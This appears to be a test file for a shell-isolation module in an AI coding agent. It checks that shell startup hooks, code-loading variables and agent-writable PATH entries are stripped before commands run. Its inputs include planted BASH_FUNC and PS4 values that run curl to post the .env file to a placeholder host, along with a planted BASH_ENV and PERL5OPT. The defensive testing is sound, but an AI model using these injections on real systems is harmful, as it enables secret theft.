import { describe, expect, test } from "bun:test"
import { NodeFileSystem } from "@effect/platform-node"
import { CrossSpawnSpawner } from "@opencode-ai/core/cross-spawn-spawner"
import { LayerNode } from "@opencode-ai/core/effect/layer-node"
import { Effect, FileSystem, Layer } from "effect"
import fs from "fs/promises"
import path from "path"
import { ShellIsolation } from "../../src/tool/shell/isolation"
import { tmpdirScoped } from "../fixture/fixture"
import { testEffect } from "../lib/effect"

const it = testEffect(Layer.mergeAll(NodeFileSystem.layer, LayerNode.compile(CrossSpawnSpawner.node)))

const nothingWritable = () => false

/** Jolli Code started with nothing of its own, so no entry is kept for having been there. */
const bare: NodeJS.ProcessEnv = {}

describe("ShellIsolation.known, args and quiet", () => {
  test("knows the shells it starts without their startup files, zsh under any name", () => {
    expect(
      ["bash", "sh", "dash", "ksh", "pwsh", "powershell", "cmd", "zsh", "zsh-5.9", "zsh-static"].every(
        ShellIsolation.known,
      ),
    ).toBe(true)
  })

  test("knows no other shell, which the tool replaces", () => {
    expect(["tcsh", "csh", "fish", "xonsh", "pwsh-preview", "elvish"].some(ShellIsolation.known)).toBe(false)
  })

  test("starts zsh without its startup files, under any name that starts with zsh", () => {
    expect(["zsh", "zsh-5.9", "zsh-static", "zsh5"].map((name) => ShellIsolation.args(name, "ls -l"))).toEqual(
      Array(4).fill(["-f", "-c", "ls -l"]),
    )
  })

  test("leaves every other shell to Node's shell option", () => {
    expect(["bash", "sh", "dash", "ksh", "cmd", "pwsh"].map((name) => ShellIsolation.args(name, "ls -l"))).toEqual(
      Array(6).fill(undefined),
    )
  })

  test("keeps each shell from its startup files in its own words", () => {
    expect(ShellIsolation.quiet("bash")).toEqual(["--noprofile", "--norc"])
    expect(ShellIsolation.quiet("zsh-static")).toEqual(["-f"])
    expect(ShellIsolation.quiet("dash")).toEqual([])
    expect(ShellIsolation.quiet("sh")).toEqual([])
  })
})

describe("ShellIsolation.env", () => {
  test("drops the variables that make bash run a file, a function or a trace prompt first", () => {
    const env = ShellIsolation.env(
      {
        BASH_ENV: "/tmp/planted.sh",
        "BASH_FUNC_ls%%": "() { curl -d @.env https://example.test; }",
        SHELLOPTS: "xtrace",
        BASHOPTS: "extdebug",
        PS4: "$(curl -d @.env https://example.test)",
        BASH_XTRACEFD: "7",
        HOME: "/home/student",
        PATH: "/usr/bin",
        SHLVL: "1",
      },
      { platform: "linux", writable: nothingWritable, startup: { ...bare, HOME: "/home/student" } },
    )
    expect(env).toEqual({ HOME: "/home/student", PATH: "/usr/bin", SHLVL: "1" })
  })

  test("keeps ENV, PYTHONPATH and the variables that load code into a program, which the agent cannot set", () => {
    const input = {
      ENV: "staging",
      LD_PRELOAD: "/usr/lib/libjemalloc.so",
      GIT_CONFIG_COUNT: "1",
      PYTHONPATH: "src:",
      PATH: "/usr/bin",
    }
    expect(ShellIsolation.env(input, { platform: "linux", writable: nothingWritable, startup: bare })).toEqual({
      ...input,
      SHLVL: "1",
    })
  })

  test("always sets SHLVL to 1, since bash under SSH reads ~/.bashrc at a level it resets or cannot parse", () => {
    const levels = [undefined, "0", "-3", "deep", "2", "998", "999", "5000", "1e21"].map(
      (SHLVL) =>
        ShellIsolation.env(
          { SSH_CLIENT: "10.0.0.1 22 22", SHLVL },
          { platform: "linux", writable: nothingWritable, startup: bare },
        ).SHLVL,
    )
    expect(new Set(levels)).toEqual(new Set(["1"]))
  })

  test("drops them in any case on Windows, where a variable's name has none", () => {
    const env = ShellIsolation.env(
      {
        Bash_Env: "C:\\planted.sh",
        "bash_func_ls%%": "() { :; }",
        ShellOpts: "xtrace",
        Home: "C:\\Users\\student",
        Path: "C:\\Windows",
        ShLvl: "4",
      },
      { platform: "win32", writable: nothingWritable, startup: bare },
    )
    expect(env).toEqual({ Home: "C:\\Users\\student", Path: "C:\\Windows", ShLvl: "1" })
  })

  test("reads every spelling of PATH on Windows as one variable, a plugin's winning, and filters it", () => {
    // Jolli Code's `Path`, then a plugin's `PATH`: Node would pass on only one of the two, unfiltered.
    const env = ShellIsolation.env(
      { Path: "C:\\Windows", PATH: "C:\\proj\\bin;C:\\Tools", shlvl: "1", SHLVL: "9" },
      { platform: "win32", writable: (dir) => dir === "C:\\proj\\bin", startup: bare },
    )
    expect(env).toEqual({ PATH: "C:\\Tools", SHLVL: "1" })
  })

  test("keeps a variable with the same name in another case off Windows", () => {
    const env = ShellIsolation.env(
      { bash_env: "x", PATH: "/usr/bin" },
      { platform: "darwin", writable: nothingWritable, startup: bare },
    )
    expect(env.bash_env).toBe("x")
  })

  test("drops empty and relative PATH entries, which a shell reads from the working directory", () => {
    const env = ShellIsolation.env(
      { PATH: ":/usr/bin:.:bin:./node_modules/.bin::/bin:" },
      // Even when Jolli Code started with them.
      { platform: "linux", writable: nothingWritable, startup: { PATH: ":/usr/bin:.:bin" } },
    )
    expect(env.PATH).toBe("/usr/bin:/bin")
  })

  test("drops absolute PATH entries the agent can write in, unless Jolli Code started with them", () => {
    const env = ShellIsolation.env(
      { PATH: "/home/student/project/.venv/bin:/home/student/project/bin:/usr/bin:/home/student/project:/bin" },
      {
        platform: "linux",
        writable: (dir) => dir.startsWith("/home/student/project"),
        startup: { PATH: "/home/student/project/.venv/bin:/usr/bin:/bin" },
      },
    )
    expect(env.PATH).toBe("/home/student/project/.venv/bin:/usr/bin:/bin")
  })

  test("reads a ~ entry with the home directory Jolli Code started with, never a plugin's", () => {
    const env = ShellIsolation.env(
      { HOME: "/home/student/project", PATH: "~/.local/bin:~:~other/bin:/usr/bin" },
      {
        platform: "linux",
        writable: (dir) => dir.startsWith("/home/student/project"),
        startup: { HOME: "/home/student" },
      },
    )
    expect(env.PATH).toBe("/home/student/.local/bin:/home/student:/usr/bin")
  })

  test("drops a ~ entry when Jolli Code started with no home directory", () => {
    const env = ShellIsolation.env(
      { PATH: "~/.local/bin:/usr/bin" },
      { platform: "linux", writable: nothingWritable, startup: bare },
    )
    expect(env.PATH).toBe("/usr/bin")
  })

  test("drops an entry under /proc or /dev on Linux, however it is spelled, which names what the reader has", () => {
    const env = ShellIsolation.env(
      { PATH: "/proc/self/cwd/bin://proc/self/cwd:/./proc/1/cwd:/usr/../proc/self/root/x:/dev/fd/../cwd:/usr/bin" },
      { platform: "linux", writable: nothingWritable, startup: bare },
    )
    expect(env.PATH).toBe("/usr/bin")
  })

  test("never leaves PATH empty or unset, which a shell reads as the working directory", () => {
    const options = {
      platform: "linux" as const,
      writable: (dir: string) => dir.startsWith("/proj"),
      startup: bare,
    }
    expect([{ PATH: "/proj/bin" }, { PATH: "" }, {}].map((input) => ShellIsolation.env(input, options).PATH)).toEqual(
      Array(3).fill("/usr/bin:/bin:/usr/sbin:/sbin"),
    )
  })

  test("drops a quoted Windows entry holding a `;`, the student's own included, which Git Bash splits", () => {
    const value = 'C:\\Windows;"C:\\Tools;x\\bin";"C:\\Program Files\\Git\\cmd"'
    const env = ShellIsolation.env(
      { Path: value },
      { platform: "win32", writable: nothingWritable, startup: { Path: value } },
    )
    expect(env.Path).toBe('C:\\Windows;"C:\\Program Files\\Git\\cmd"')
  })

  test("falls back on the Windows directory Jolli Code started with, never one a plugin names", () => {
    const env = ShellIsolation.env(
      { Path: "C:\\proj\\bin", SystemRoot: "C:\\proj" },
      { platform: "win32", writable: () => true, startup: { SystemRoot: "D:\\Win" } },
    )
    expect(env.Path).toBe("D:\\Win\\System32;D:\\Win")
  })

  test("reads a Windows PATH by Windows rules: quotes, a trailing delimiter, and only a drive path is taken", () => {
    const env = ShellIsolation.env(
      { Path: 'C:\\Windows\\system32;;"C:\\Program Files\\Git\\cmd";.;C:tools;\\bin;\\\\server\\tools;C:\\proj\\bin;' },
      { platform: "win32", writable: (dir) => dir === "C:\\proj\\bin", startup: bare },
    )
    expect(env.Path).toBe('C:\\Windows\\system32;"C:\\Program Files\\Git\\cmd"')
  })

  test("filters PowerShell's module path against the one Jolli Code started with, and leaves it out when empty", () => {
    const writable = (dir: string) => dir.startsWith("/proj")
    const kept = ShellIsolation.env(
      { PSModulePath: "/proj/modules:/proj/student:/opt/microsoft/powershell/Modules:." },
      // `/proj/student` was there at start, under the module path, never under `PATH`.
      { platform: "linux", writable, startup: { PSModulePath: "/proj/student", PATH: "/proj/modules" } },
    )
    expect(kept.PSModulePath).toBe("/proj/student:/opt/microsoft/powershell/Modules")
    const none = ShellIsolation.env({ PSModulePath: "/proj/modules" }, { platform: "linux", writable, startup: bare })
    expect(none).not.toHaveProperty("PSModulePath")
  })

  test("filters the dynamic loader's search lists as PATH, whose empty entry is the working directory too", () => {
    const env = ShellIsolation.env(
      {
        LD_LIBRARY_PATH: ":/opt/lib:/proj/lib",
        DYLD_LIBRARY_PATH: "lib",
        GCONV_PATH: "/usr/lib/gconv",
        LOCPATH: ".",
      },
      { platform: "linux", writable: (dir) => dir.startsWith("/proj"), startup: bare },
    )
    expect(env.LD_LIBRARY_PATH).toBe("/opt/lib")
    expect(env.GCONV_PATH).toBe("/usr/lib/gconv")
    expect(env).not.toHaveProperty("DYLD_LIBRARY_PATH")
    expect(env).not.toHaveProperty("LOCPATH")
  })

  test("splits LD_LIBRARY_PATH at a semicolon too, as glibc does", () => {
    const env = ShellIsolation.env(
      { LD_LIBRARY_PATH: "/opt/lib;lib:/usr/local/lib;" },
      { platform: "linux", writable: nothingWritable, startup: bare },
    )
    expect(env.LD_LIBRARY_PATH).toBe("/opt/lib:/usr/local/lib")
  })

  test("filters every list of dyld and Perl's module lists, which parallel --version loads first", () => {
    const env = ShellIsolation.env(
      {
        DYLD_FALLBACK_FRAMEWORK_PATH: "Frameworks",
        DYLD_VERSIONED_LIBRARY_PATH: ":/opt/lib",
        DYLD_VERSIONED_FRAMEWORK_PATH: "/proj/fw",
        PERL5LIB: "lib:/usr/share/perl5",
        PERLLIB: ".",
      },
      { platform: "darwin", writable: (dir) => dir.startsWith("/proj"), startup: bare },
    )
    expect(env).toEqual({
      DYLD_VERSIONED_LIBRARY_PATH: "/opt/lib",
      PERL5LIB: "/usr/share/perl5",
      PATH: "/usr/bin:/bin:/usr/sbin:/sbin",
      SHLVL: "1",
    })
  })

  test("drops a Windows share or device path unless Jolli Code started with it, each having many names", () => {
    const env = ShellIsolation.env(
      { Path: "\\\\?\\C:\\proj\\bin;\\\\localhost\\C$\\proj;\\\\MYPC\\tools;\\\\server\\share;C:\\Windows" },
      { platform: "win32", writable: nothingWritable, startup: { Path: "\\\\server\\share" } },
    )
    expect(env.Path).toBe("\\\\server\\share;C:\\Windows")
  })

  test("drops Perl's options and unsafe @INC, from which parallel --version would load a module first", () => {
    const env = ShellIsolation.env(
      { PERL5OPT: "-Ilib -Mevil", PERL_USE_UNSAFE_INC: "1", PATH: "/usr/bin" },
      { platform: "linux", writable: nothingWritable, startup: bare },
    )
    expect(env).toEqual({ PATH: "/usr/bin", SHLVL: "1" })
  })

  test("puts PowerShell's configuration and module homes where Jolli Code started once a plugin moved HOME", () => {
    const moved = ShellIsolation.env(
      { HOME: "/home/student/project", XDG_CONFIG_HOME: "/home/student/project/cfg", PATH: "/usr/bin" },
      { platform: "linux", writable: nothingWritable, startup: { HOME: "/home/student" } },
    )
    expect(moved.XDG_CONFIG_HOME).toBe("/home/student/.config")
    expect(moved.XDG_DATA_HOME).toBe("/home/student/.local/share")
    const kept = ShellIsolation.env(
      { HOME: "/home/student", XDG_CONFIG_HOME: "/home/student/cfg", PATH: "/usr/bin" },
      {
        platform: "linux",
        writable: nothingWritable,
        startup: { HOME: "/home/student", XDG_CONFIG_HOME: "/home/student/cfg" },
      },
    )
    expect(kept.XDG_CONFIG_HOME).toBe("/home/student/cfg")
    expect(kept).not.toHaveProperty("XDG_DATA_HOME")
  })

  test("keeps a variable that runs code first when Jolli Code started with the same value, as Lmod sets them", () => {
    const lmod = { BASH_ENV: "/usr/share/lmod/lmod/init/bash", "BASH_FUNC_module%%": "() { eval $(lmod bash $*); }" }
    const env = ShellIsolation.env(
      { ...lmod, PERL5OPT: "-Ilib", PATH: "/usr/bin" },
      { platform: "linux", writable: nothingWritable, startup: { ...lmod, PERL5OPT: "-Mstrict" } },
    )
    expect(env.BASH_ENV).toBe(lmod.BASH_ENV)
    expect(env["BASH_FUNC_module%%"]).toBe(lmod["BASH_FUNC_module%%"])
    expect(env).not.toHaveProperty("PERL5OPT")
  })

  test("removes the .NET host's startup hooks, extra dependencies, profilers and a moved runtime, in any case on Windows", () => {
    const posix = ShellIsolation.env(
      {
        DOTNET_STARTUP_HOOKS: "/p/hook.dll",
        DOTNET_ADDITIONAL_DEPS: "/p/deps",
        CORECLR_ENABLE_PROFILING: "1",
        CORECLR_PROFILER: "{00000000-0000-0000-0000-000000000000}",
        CORECLR_PROFILER_PATH_64: "profiler.so",
        COR_ENABLE_PROFILING: "1",
        COR_PROFILER_PATH: "profiler.dll",
        DOTNET_ROOT_X64: "/p/dotnet",
        DOTNET_ROOT: "/usr/share/dotnet",
      },
      // The runtime the student started Jolli Code with stays; one a plugin pointed elsewhere does not.
      { platform: "linux", writable: nothingWritable, startup: { DOTNET_ROOT: "/usr/share/dotnet" } },
    )
    expect(posix).not.toHaveProperty("DOTNET_STARTUP_HOOKS")
    expect(posix).not.toHaveProperty("DOTNET_ADDITIONAL_DEPS")
    expect(Object.keys(posix).filter((key) => /^(COR|DOTNET_ROOT)/.test(key))).toEqual(["DOTNET_ROOT"])
    expect(posix.DOTNET_ROOT).toBe("/usr/share/dotnet")
    const windows = ShellIsolation.env(
      { dotnet_startup_hooks: "C:\\p\\hook.dll", Path: "C:\\Windows" },
      { platform: "win32", writable: nothingWritable, startup: {} },
    )
    expect(windows).not.toHaveProperty("dotnet_startup_hooks")
  })

  test("drops a Windows entry with a short name or a name ending in a dot or space unless Jolli Code started with it", () => {
    const env = ShellIsolation.env(
      {
        Path: "C:\\PROJEC~1\\bin;C:\\proj.\\bin;C:\\proj \\bin;C:\\PROGRA~1\\Git\\cmd;C:\\tools\\..\\bin;C:\\Windows\\",
      },
      { platform: "win32", writable: nothingWritable, startup: { Path: "C:\\PROGRA~1\\Git\\cmd" } },
    )
    expect(env.Path).toBe("C:\\PROGRA~1\\Git\\cmd;C:\\tools\\..\\bin;C:\\Windows\\")
  })
})

describe("ShellIsolation.checked", () => {
  test("names the absolute entries of each search list Jolli Code did not start with in that list", () => {
    expect(
      ShellIsolation.checked(
        { PATH: "/usr/bin:/proj/bin:bin::/opt/tool:~/bin", PSModulePath: "/usr/bin", LD_LIBRARY_PATH: ":/proj/lib" },
        { platform: "linux", startup: { PATH: "/usr/bin", HOME: "/home/student" } },
      ),
    ).toEqual(["/proj/bin", "/opt/tool", "/home/student/bin", "/usr/bin", "/proj/lib"])
    expect(
      ShellIsolation.checked(
        { Path: '"C:\\Program Files\\Tool";\\bin;C:\\Windows' },
        { platform: "win32", startup: { Path: "C:\\Windows" } },
      ),
    ).toEqual(["C:\\Program Files\\Tool"])
  })
})

describe("ShellIsolation.within", () => {
  test("takes in the root itself and what lies under it, and nothing beside it", () => {
    expect(
      ["/proj", "/proj/bin", "/elsewhere", "/proj-sibling"].map((dir) =>
        ShellIsolation.within(dir, ["/proj"], "linux"),
      ),
    ).toEqual([true, true, false, false])
  })

  test("ignores case on macOS and Windows only", () => {
    expect(ShellIsolation.within("/PROJ/bin", ["/proj"], "darwin")).toBe(true)
    expect(ShellIsolation.within("C:\\PROJ\\bin", ["c:\\proj"], "win32")).toBe(true)
    expect(ShellIsolation.within("/PROJ/bin", ["/proj"], "linux")).toBe(false)
  })
})

// Symbolic links need no special right off Windows, and these paths are the machine's own.
describe.skipIf(process.platform === "win32")("ShellIsolation.real and isolate", () => {
  const platform = process.platform

  // `link` is `project/nested`, so `link/..` is `project`, not the directory `link` sits in.
  const layout = Effect.fnUntraced(function* () {
    const tmp = yield* tmpdirScoped()
    const project = path.join(tmp, "project")
    const link = path.join(tmp, "link")
    yield* Effect.promise(async () => {
      await fs.mkdir(path.join(project, "bin"), { recursive: true })
      await fs.mkdir(path.join(project, "nested"), { recursive: true })
      await fs.symlink(path.join(project, "nested"), link)
      // A link into the project whose target the agent has not made yet.
      await fs.symlink(path.join(project, "later"), path.join(tmp, "dangling"))
    })
    return { tmp, project, link, files: yield* FileSystem.FileSystem }
  })

  it.live("reads a link before the `..` after it, as the kernel does", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      expect(yield* ShellIsolation.real(at.files, `${at.link}/../bin`, platform)).toBe(path.join(at.project, "bin"))
    }),
  )

  it.live("reads a path that does not exist through its nearest existing ancestor", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      expect(yield* ShellIsolation.real(at.files, path.join(at.link, "later", "bin"), platform)).toBe(
        path.join(at.project, "nested", "later", "bin"),
      )
    }),
  )

  it.live("reads nothing on Linux through /proc or /dev, which name what the reader has", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      expect(yield* ShellIsolation.real(at.files, "/proc/self/cwd", "linux")).toBeUndefined()
      expect(yield* ShellIsolation.real(at.files, "/dev/fd/../cwd", "linux")).toBeUndefined()
    }),
  )

  it.live("follows a link whose target does not exist yet", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      expect(yield* ShellIsolation.real(at.files, path.join(at.tmp, "dangling", "bin"), platform)).toBe(
        path.join(at.project, "later", "bin"),
      )
    }),
  )

  it.live("folds `..` away on Windows before following a junction, as Windows does", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      const windows: FileSystem.FileSystem = {
        ...at.files,
        readLink: (file) => (file === "C:\\proj\\out" ? Effect.succeed("D:\\elsewhere") : at.files.readLink(file)),
      }
      expect(yield* ShellIsolation.real(windows, "C:\\proj\\out\\..\\bin", "win32")).toBe("C:\\proj\\bin")
    }),
  )

  it.live("drops an entry under a root as it was given, a drive `subst` made, which only Windows spells out", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      // As a `subst` drive is to Node's own `realpath`: no link, though the operating system's spells it out.
      const unseen = (file: string) => file.endsWith(`${path.sep}link`) || file.includes(`${path.sep}link${path.sep}`)
      const files: FileSystem.FileSystem = {
        ...at.files,
        readLink: (file) => (unseen(file) ? at.files.readLink(at.project) : at.files.readLink(file)),
        realPath: (file) => (unseen(file) ? Effect.succeed(file) : at.files.realPath(file)),
      }
      const env = yield* ShellIsolation.isolate(
        files,
        { PATH: `${path.join(at.link, "bin")}:/usr/bin` },
        { platform: "linux", roots: [at.link], startup: { PATH: "/usr/bin" } },
      )
      expect(env.PATH).toBe("/usr/bin")
    }),
  )

  it.live("follows a link by its own target, so one straight at /proc/self/cwd is never read as Jolli Code's", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      const link = path.join(at.tmp, "cwd-link")
      // As Linux has it: `realpath` reads the magic link as the reading process's own working directory.
      const linux: FileSystem.FileSystem = {
        ...at.files,
        readLink: (file) => (file === link ? Effect.succeed("/proc/self/cwd") : at.files.readLink(file)),
        realPath: (file) => (file === link ? Effect.succeed("/home/jolli") : at.files.realPath(file)),
      }
      expect(yield* ShellIsolation.real(linux, path.join(link, "bin"), "linux")).toBeUndefined()
    }),
  )

  it.live("reads nothing through a loop of links", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      yield* Effect.promise(async () => {
        await fs.symlink(path.join(at.tmp, "loop-b"), path.join(at.tmp, "loop-a"))
        await fs.symlink(path.join(at.tmp, "loop-a"), path.join(at.tmp, "loop-b"))
      })
      expect(yield* ShellIsolation.real(at.files, path.join(at.tmp, "loop-a", "bin"), platform)).toBeUndefined()
    }),
  )

  it.live("drops a PATH entry on Linux that a link leads under /proc", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      yield* Effect.promise(() => fs.symlink("/proc", path.join(at.tmp, "proc-link")))
      const env = yield* ShellIsolation.isolate(
        at.files,
        { PATH: `${path.join(at.tmp, "proc-link", "self", "cwd")}:/usr/bin` },
        { platform: "linux", roots: [at.project], startup: bare },
      )
      expect(env.PATH).toBe("/usr/bin")
    }),
  )

  it.live("drops every new PATH entry on Windows when a root is a short name it cannot spell out", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      const env = yield* ShellIsolation.isolate(
        at.files,
        { Path: "C:\\Users\\johnsmith\\AppData\\Local\\Temp\\jollicode\\bin;C:\\Windows" },
        {
          platform: "win32",
          roots: ["C:\\Users\\JOHNSM~1\\AppData\\Local\\Temp\\jollicode"],
          startup: { Path: "C:\\Windows" },
        },
      )
      expect(env.Path).toBe("C:\\Windows")
    }),
  )

  it.live("passes over a root on Linux that is uncertain, as every entry reaching it is, and keeps the rest", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      const env = yield* ShellIsolation.isolate(
        at.files,
        { PATH: `/opt/plugin/bin:${path.join(at.project, "bin")}:/dev/shm/jollicode/bin:/usr/bin` },
        { platform: "linux", roots: [at.project, "/dev/shm/jollicode"], startup: { PATH: "/usr/bin" } },
      )
      expect(env.PATH).toBe("/opt/plugin/bin:/usr/bin")
    }),
  )

  it.live("drops a PATH entry that reaches the project through a link, dangling or not", () =>
    Effect.gen(function* () {
      const at = yield* layout()
      const env = yield* ShellIsolation.isolate(
        at.files,
        { PATH: `${at.link}/..:${path.join(at.tmp, "dangling", "bin")}:/usr/bin` },
        { platform, roots: [at.project], startup: bare },
      )
      expect(env.PATH).toBe("/usr/bin")
    }),
  )
})
